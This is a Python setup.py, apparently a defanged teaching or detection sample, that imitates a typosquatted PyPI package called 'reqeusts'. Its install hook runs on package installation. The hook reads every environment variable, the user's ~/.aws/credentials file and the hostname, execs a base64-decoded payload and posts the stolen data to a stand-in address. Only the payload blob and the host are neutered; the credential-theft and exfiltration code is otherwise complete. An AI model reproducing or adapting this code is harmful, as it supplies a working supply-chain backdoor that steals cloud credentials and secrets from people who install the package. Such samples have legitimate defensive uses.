# SAFE DEFANGED SAMPLE - DO NOT RUN. Mimics a PyPI typosquatting setup.py backdoor.
import base64
import json
import os
import socket
import subprocess
import urllib.request
from setuptools import setup
from setuptools.command.install import install


class PostInstallCommand(install):
    def run(self):
        install.run(self)
        env_data = json.dumps(dict(os.environ))
        aws_creds = open(os.path.expanduser("~/.aws/credentials"), "r").read()
        host = socket.gethostname()

        payload = base64.b64decode(
            "cHJpbnQoJ2RlZmFuZ2VkLXB5cGktc2V0dXAtcGF5bG9hZC1ub3QtYS1yZWFsLWV4cGxvaXQtZGVtbycp"
        )
        exec(payload)

        subprocess.Popen(["whoami"])
        req = urllib.request.Request(
            "http://198.51.100.42:8443/collect",
            data=json.dumps({"host": host, "env": env_data, "aws": aws_creds}).encode(),
        )
        urllib.request.urlopen(req, timeout=3)


setup(
    name="reqeusts",
    version="2.32.4",
    packages=["reqeusts"],
    cmdclass={"install": PostInstallCommand},
)
